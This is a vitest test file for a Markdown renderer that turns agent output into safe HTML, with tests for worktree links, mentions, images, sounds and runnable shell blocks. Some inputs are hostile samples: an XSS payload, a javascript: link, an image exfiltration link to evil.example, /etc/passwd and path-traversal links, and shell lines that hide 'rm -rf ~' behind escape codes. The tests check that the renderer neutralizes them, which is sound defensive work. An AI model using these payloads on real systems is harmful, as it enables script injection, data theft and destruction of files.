import { describe, expect, it } from 'vitest';
import { changedFileIn, renderMarkdown, worktreePath } from './markdown.ts';

describe('worktreePath', () => {
	const root = '/work/tree';

	it('finds paths in the worktree, relative or absolute', () => {
		expect(worktreePath('assets/audio/', root)).toEqual({ path: 'assets/audio' });
		expect(worktreePath('./assets/audio', root)).toEqual({ path: 'assets/audio' });
		expect(worktreePath('/work/tree/assets/', root)).toEqual({ path: 'assets' });
		expect(worktreePath('/work/tree', root)).toEqual({ path: '.' });
		expect(worktreePath('.context/shot.png', root)).toEqual({ path: '.context/shot.png' });
		expect(worktreePath('README.md', root)).toEqual({ path: 'README.md' });
	});

	it('takes a line, and drops a column', () => {
		expect(worktreePath('src/app.ts:12', root)).toEqual({ path: 'src/app.ts', line: 12 });
		expect(worktreePath('/work/tree/app.ts:3:7', root)).toEqual({ path: 'app.ts', line: 3 });
	});

	it('leaves out what cannot be a path in the worktree', () => {
		expect(worktreePath('assets', root)).toBeUndefined();
		expect(worktreePath('/tmp/shots/', root)).toBeUndefined();
		expect(worktreePath('~/src/', root)).toBeUndefined();
		expect(worktreePath('../other/', root)).toBeUndefined();
		expect(worktreePath('https://example.com/a/', root)).toBeUndefined();
		expect(worktreePath('pnpm --filter web/', root)).toBeUndefined();
		expect(worktreePath('assets/', undefined)).toBeUndefined();
	});
});

describe('renderMarkdown', () => {
	it('marks explicit pings in prose, keeping punctuation and Markdown intact', () => {
		const mentions = { names: ['Dev', 'Dev Team', 'QA+1', 'A-B'], inline: new Set<string>() };
		const html = renderMarkdown('**@Dev Team**: ask @QA+1, @Dev and @A-B. Thanks, @Dev!', {
			mentions
		});
		expect(html).toContain('<strong><span');
		expect(html).toContain('>@Dev Team</span></strong>: ask ');
		expect(html).toContain('>@QA+1</span>,');
		expect(html).toContain('>@A-B</span>.');
		expect(html.match(/>@Dev<\/span>/g)).toHaveLength(2);
		expect([...mentions.inline]).toEqual(['Dev Team', 'QA+1', 'Dev', 'A-B']);
	});

	it('leaves other names, code, links, addresses and partial names alone', () => {
		const mentions = { names: ['Dev'], inline: new Set<string>() };
		const text = [
			'@Reviewer, @Developer, @Dev-Team, @Dev.test, @Dev/pkg, @Dev_2, @Devé, me@Dev.org',
			'[@Dev](https://example.org/@Dev) and `@Dev`',
			'```\n@Dev\n```'
		].join('\n\n');
		expect(renderMarkdown(text, { mentions })).toBe(renderMarkdown(text));
		expect(mentions.inline.size).toBe(0);
	});

	it('escapes the displayed name of a ping', () => {
		const mentions = { names: ['R&D <img>'], inline: new Set<string>() };
		expect(renderMarkdown('@R&D <img>', { mentions })).toContain('>@R&amp;D &lt;img&gt;</span>');
	});

	it('marks code and links that may name a file or directory in the worktree', () => {
		const root = '/work/tree';
		expect(renderMarkdown('Under `assets/audio/`.', { root })).toContain(
			'<code data-path="assets/audio">assets/audio/</code>'
		);
		expect(renderMarkdown('See `src/app.ts:12`.', { root })).toContain(
			'<code data-path="src/app.ts" data-line="12">src/app.ts:12</code>'
		);
		expect(renderMarkdown('[the takes](assets/audio/)', { root })).toContain(
			'<span data-path="assets/audio">the takes</span>'
		);
		expect(renderMarkdown('`assets/audio/`')).not.toContain('data-path');
	});

	it('escapes raw HTML', () => {
		expect(renderMarkdown('<img src=x onerror=alert(1)>')).not.toContain('<img');
	});

	it('renders images as links, so displaying output never loads remote resources', () => {
		const html = renderMarkdown('![secret "data"](https://evil.example/?q=1&x="2")');
		expect(html).not.toContain('<img');
		expect(html).toContain(
			'<a href="https://evil.example/?q=1&amp;x=%222%22">secret &quot;data&quot;</a>'
		);
	});

	it('shows pictures the agent has where it works, served by the forge', () => {
		const html = renderMarkdown('![The "new" page](shots/new%20page.png)', {
			pictures: '/workspaces/w1/picture'
		});
		expect(html).toContain('src="/workspaces/w1/picture?path=shots%2Fnew%20page.png"');
		expect(html).toContain('alt="The &quot;new&quot; page"');
		expect(html).toContain('data-picture="shots/new page.png"');
		expect(renderMarkdown('![x](/tmp/a.png)', { pictures: '/p' })).toContain(
			'src="/p?path=%2Ftmp%2Fa.png"'
		);
		expect(renderMarkdown('![x](a.png)', { pictures: '/p?at=3.1' })).toContain(
			'src="/p?at=3.1&amp;path=a.png"'
		);
	});

	it('plays sounds the agent has where it works', () => {
		const html = renderMarkdown('![Jump](assets/jump.wav)', { pictures: '/workspaces/w1/picture' });
		expect(html).toContain('data-sound="/workspaces/w1/picture?path=assets%2Fjump.wav"');
		expect(html).toContain('data-label="Jump"');
		expect(html).toContain('data-sound-path="assets/jump.wav"');
		// (neither `data-path` nor `data-file`: those make it open the file when clicked)
		expect(html).not.toMatch(/data-(path|file)=/);
		expect(html).not.toContain('<img');
		expect(renderMarkdown('![x](https://example.com/a.mp3)', { pictures: '/p' })).not.toContain(
			'data-sound'
		);
	});

	it('never loads a picture from elsewhere, nor any without a workspace to ask', () => {
		for (const src of ['https://evil.example/a.png', '//evil.example/a.png', 'HTTP://evil.example'])
			expect(renderMarkdown(`![x](${src})`, { pictures: '/p' })).not.toContain('<img');
		expect(renderMarkdown('![x](a.png)')).toBe('<p><a href="a.png">x</a></p>\n');
	});

	it('marks Mermaid and SVG code blocks as diagrams, to be drawn in their place', () => {
		expect(renderMarkdown('```mermaid\nflowchart LR\n  A --> B\n```')).toContain(
			'<div class="code-block" data-diagram="mermaid">'
		);
		expect(renderMarkdown('```svg\n<svg/>\n```')).toContain('data-diagram="svg"');
		expect(renderMarkdown('```ts\nconst a = 1;\n```')).not.toContain('data-diagram');
	});

	it('opens absolute worktree citations with an optional line and a formatted label', () => {
		const options = { root: '/work/tree', file: (name: string) => name };
		const html = renderMarkdown(
			'[`line`](</work/tree/a b.ts:139>) [whole](/work/tree/a%20b.ts "Read A & B")',
			options
		);
		expect(html).toContain('data-source="a b.ts" data-line="139"><code>line</code></button>');
		expect(html).toContain('data-source="a b.ts" title="Read A &amp; B">whole</button>');
		expect(html).not.toContain('data-file');
	});

	it('opens file:// links into the worktree, and says where others lead', () => {
		const render = (text: string) => renderMarkdown(text, { root: '/work/tree' });
		expect(render('[Open](file:///work/tree/.context/a%20b.html#1/4/0)')).toBe(
			'<p><button type="button" data-source=".context/a b.html" data-fragment="#1/4/0">Open</button></p>\n'
		);
		expect(render('[`x`](file://localhost/work/tree/x.ts:12)')).toContain(
			'data-source="x.ts" data-line="12"><code>x</code></button>'
		);
		expect(render('[Open](.context/a.html#1/4)')).toContain('data-fragment="#1/4"');
		expect(render('<file:///work/tree/x.ts>')).toContain('data-source="x.ts"');
		expect(render('[dir](file:///work/tree/src/)')).toContain('data-source="src"');
		expect(render('[root](file:///work/tree/)')).toContain('data-source="."');
		for (const path of ['/etc/passwd', '/work/tree/../private', '/work/tree-other/a'])
			expect(render(`[label](file://${path})`)).toBe(
				`<p><span>label</span> (<code>${path}</code>)</p>\n`
			);
		expect(renderMarkdown('[label](file:///a/b)')).not.toContain('href');
		expect(render('[label](file://server/share)')).not.toMatch(/<(a|button)/);
		expect(render('[label](javascript:alert(1))')).not.toContain('<a');
	});

	it('shows pictures linked with file://', () => {
		expect(renderMarkdown('![shot](file:///work/a%20b.png)', { pictures: '/picture' })).toContain(
			'src="/picture?path=%2Fwork%2Fa%20b.png"'
		);
	});

	it('opens relative worktree links in diff panes unless they cite a line', () => {
		const html = renderMarkdown('[`test`](./src/../tests/a%20b.ts:42) [read](README#usage)', {
			root: '/work/tree',
			file: () => 'another.ts'
		});
		expect(html).toContain('data-source="tests/a b.ts" data-line="42"><code>test</code></button>');
		expect(html).toContain('data-file="README">read</button>');
		expect(renderMarkdown('[read](README)')).not.toContain('<a');
	});

	it.each(['/work/tree', undefined])('keeps links to pages and the web with root %s', (root) => {
		for (const href of [
			'#here',
			'?query',
			'?agent=a1',
			'?skill=review',
			'/',
			'/archive',
			'/repos/geordi',
			'/repos/geordi/issues/3',
			'/repos/geordi/milestones/2',
			'/images/3f2a',
			'/workspaces/w1/download?path=a.png',
			'/settings',
			'/repos/geordi/pulls/12',
			'/settings/general',
			'/workspaces/w1?agent=a1#x',
			'//example.com/x',
			'https://example.com/x',
			'mailto:a@example.com'
		])
			expect(renderMarkdown(`[label](${href})`, { root })).toContain(`<a href="${href}"`);
	});

	it('says where a local link leads that it cannot open, instead of linking to no page', () => {
		const says = (href: string, path: string, root?: string) =>
			expect(renderMarkdown(`[label](${href})`, { root })).toBe(
				`<p><span>label</span> (<code>${path}</code>)</p>\n`
			);
		// outside the worktree
		says('../outside', '../outside', '/work/tree');
		says('src/%2e%2e/%2e%2e/private', 'src/../../private', '/work/tree');
		says('/work/tree-other/a', '/work/tree-other/a', '/work/tree');
		says('/work/tree/%2e%2e/private', '/work/tree/../private', '/work/tree');
		says('/work/tree/app?q=1', '/work/tree/app?q=1', '/work/tree');
		says('/workspaces/../tmp/x.png', '/workspaces/../tmp/x.png', '/work/tree');
		// where only the first part is a page's
		for (const path of [
			'/workspaces/other/.context/report.pdf',
			'/repos/app/src/index.md',
			'/archive/screenshots/result.png',
			'/images/logo.png',
			'/settings/app.json',
			'/repos'
		])
			says(path, path, '/work/tree');
		says('/tmp/a%20b.png', '/tmp/a b.png', '/work/tree');
		// where the worktree is not known (yet)
		says('.context/x.png', '.context/x.png');
		says('.context/', '.context/');
		says('/work/tree/a.ts:3', '/work/tree/a.ts:3');
		expect(renderMarkdown('[x.png](.context/x.png)', { root: '/work/tree' })).toContain(
			'<button type="button" data-file=".context/x.png">x.png</button>'
		);
	});

	it('says a path once where it is the label already', () => {
		expect(renderMarkdown('[`/tmp/x.png`](/tmp/x.png)')).toBe(
			'<p><span><code>/tmp/x.png</code></span></p>\n'
		);
		expect(renderMarkdown('[/tmp/x](file:///tmp/x)')).toBe('<p><span>/tmp/x</span></p>\n');
	});

	it('leaves images out when recognizing citations', () => {
		const options = { root: '/work/tree', pictures: '/picture' };
		expect(renderMarkdown('![shot](/work/tree/shot.png)', options)).toContain(
			'data-picture="/work/tree/shot.png"'
		);
	});

	it('resolves document links and pictures from the Markdown file', () => {
		const options = { documentPath: 'docs/guide/start.md', pictures: '/picture?file' };
		expect(renderMarkdown('[Read](../notes.md)', options)).toContain('data-source="docs/notes.md"');
		expect(renderMarkdown('![Logo](img/logo.png)', options)).toContain(
			'path=docs%2Fguide%2Fimg%2Flogo.png'
		);
		expect(renderMarkdown('![Outside](../../../secret.png)', options)).not.toContain('<img');
		expect(renderMarkdown('![Remote](https://example.org/logo.png)', options)).not.toContain(
			'<img'
		);
	});

	it('highlights known languages for both themes', () => {
		const html = renderMarkdown('```ts\nconst a = 1;\n```');
		expect(html).toContain('--shiki-light');
		expect(html).toContain('--shiki-dark');
		expect(html).toContain('data-copy');
	});

	it('renders unknown languages as plain, escaped code', () => {
		const html = renderMarkdown('```nonsense\n<b>hi</b>\n```');
		expect(html).not.toContain('<b>');
		expect(html).toContain('hi');
	});

	it('keeps the line in a citation even for a changed file', () => {
		const html = renderMarkdown('`src/policy.ts:12:3`', {
			root: '/wt',
			file: () => 'src/policy.ts'
		});
		expect(html).toContain('data-path="src/policy.ts" data-line="12"');
		expect(html).not.toContain('data-file');
	});
	it('links code that names a changed file to its diff', () => {
		const file = (code: string) => (code === 'a "b".ts' ? 'a "b".ts' : undefined);
		expect(renderMarkdown('See `a "b".ts` and `c.ts`.', { file })).toBe(
			'<p>See <button type="button" data-file="a &quot;b&quot;.ts" title="Show the changes to this file"><code>a &quot;b&quot;.ts</code></button> and <code>c.ts</code>.</p>\n'
		);
		expect(renderMarkdown('```\na "b".ts\n```', { file })).not.toContain('data-file');
	});
});

describe('changedFileIn', () => {
	const changed = new Set(['src/a.ts', 'README.md']);

	it('finds changed files named as they are, relative or absolute, with a line', () => {
		expect(changedFileIn('src/a.ts', changed)).toBe('src/a.ts');
		expect(changedFileIn('./src/a.ts', changed)).toBe('src/a.ts');
		expect(changedFileIn('src/a.ts:12', changed)).toBe('src/a.ts');
		expect(changedFileIn('src/a.ts:12:3', changed)).toBe('src/a.ts');
		expect(changedFileIn('/w/t/README.md', changed, '/w/t')).toBe('README.md');
	});

	it('finds nothing else', () => {
		expect(changedFileIn('a.ts', changed)).toBeUndefined();
		expect(changedFileIn('src/b.ts', changed)).toBeUndefined();
		expect(changedFileIn('/elsewhere/README.md', changed, '/w/t')).toBeUndefined();
		expect(changedFileIn('pnpm test', changed)).toBeUndefined();
	});
});

describe('agent review findings', () => {
	const options = { root: '/repo', agentDirectives: true };
	const finding = String.raw`::code-comment{file="src/a b.ts" priority=P1 start=8 end=10 title="Fix the boundary" body="Keep \"}\" and <script> literal."}`;
	it('renders adjacent findings and keeps surrounding paragraphs', () => {
		const html = renderMarkdown(['Before', finding, finding, 'After'].join('\n'), options);
		expect(html.match(/data-source="src\/a b.ts" data-line="8"/g)).toHaveLength(2);
		expect(html).toContain('[P1] Fix the boundary');
		expect(html).toContain('Keep &quot;}&quot; and &lt;script&gt; literal.');
		expect(html).toContain('<p>Before</p>');
		expect(html).toContain('<p>After</p>');
	});
	it('keeps examples and incomplete findings literal', () => {
		for (const text of [
			'```\n' + finding + '\n```',
			'`' + finding + '`',
			'> ' + finding,
			'    ' + finding,
			finding.slice(0, -1)
		]) {
			expect(renderMarkdown(text, options)).not.toContain('data-source');
		}
		expect(renderMarkdown(finding, { root: '/repo' })).toContain('::code-comment');
		expect(renderMarkdown(finding.replace('src/a b.ts', '../private'), options)).not.toContain(
			'data-source'
		);
	});
});

describe('runnable code blocks', () => {
	const options = { canRun: true };
	it('offers Run for a complete sh fence when the caller can run it', () => {
		const code = '~~~sh\necho hello\n~~~';
		expect(renderMarkdown(code, options)).toContain('data-run');
		expect(renderMarkdown(code)).not.toContain('data-run');
		expect(renderMarkdown('> ```sh\n> pwd\n> ```', options)).toContain('data-run');
	});

	it.each([
		'echo a\x1b[8mrm -rf ~',
		'echo \u202egnp.exe',
		'ls\u200b',
		'echo ok\x08\x08rm',
		'a\x07'
	])('offers no Run for %j, which would not run as shown', (code) => {
		const html = renderMarkdown('~~~sh\n' + code + '\n~~~', options);
		expect(html).not.toContain('data-run');
		expect(html).toContain('data-copy');
	});

	it('runs tabs, several lines and other scripts', () => {
		expect(renderMarkdown('~~~sh\nif true; then\n\techo "héllo 你好"\nfi\n~~~', options)).toContain(
			'data-run'
		);
	});

	it.each(['bash', 'shell', 'zsh', 'SH', 'sh example', ''])('leaves %j copy-only', (tag) => {
		const html = renderMarkdown('~~~' + tag + '\npwd\n~~~', options);
		expect(html).not.toContain('data-run');
		expect(html).toContain('data-copy');
	});

	it.each([
		'~~~sh',
		'~~~sh\necho',
		'~~~sh\npwd\n',
		'~~~~sh\npwd\n~~~',
		'> ~~~sh\n> pwd\n\nOutside'
	])('waits for a closing fence in %j', (source) => {
		expect(renderMarkdown(source, options)).not.toContain('data-run');
	});
});

it('preserves Markdown around pills and keeps their contents out of the HTML', () => {
	const body = '![picture](./test.png)';
	for (const prefix of ['**Check** ', '```\n']) {
		const html = renderMarkdown(prefix + body, {
			pills: [{ from: prefix.length, to: prefix.length + body.length, kind: 'text' }]
		});
		expect(html).toContain('<span data-pill></span>');
		expect(html).not.toContain('test.png');
		if (prefix.startsWith('*')) expect(html).toContain('<strong>Check</strong>');
	}
});
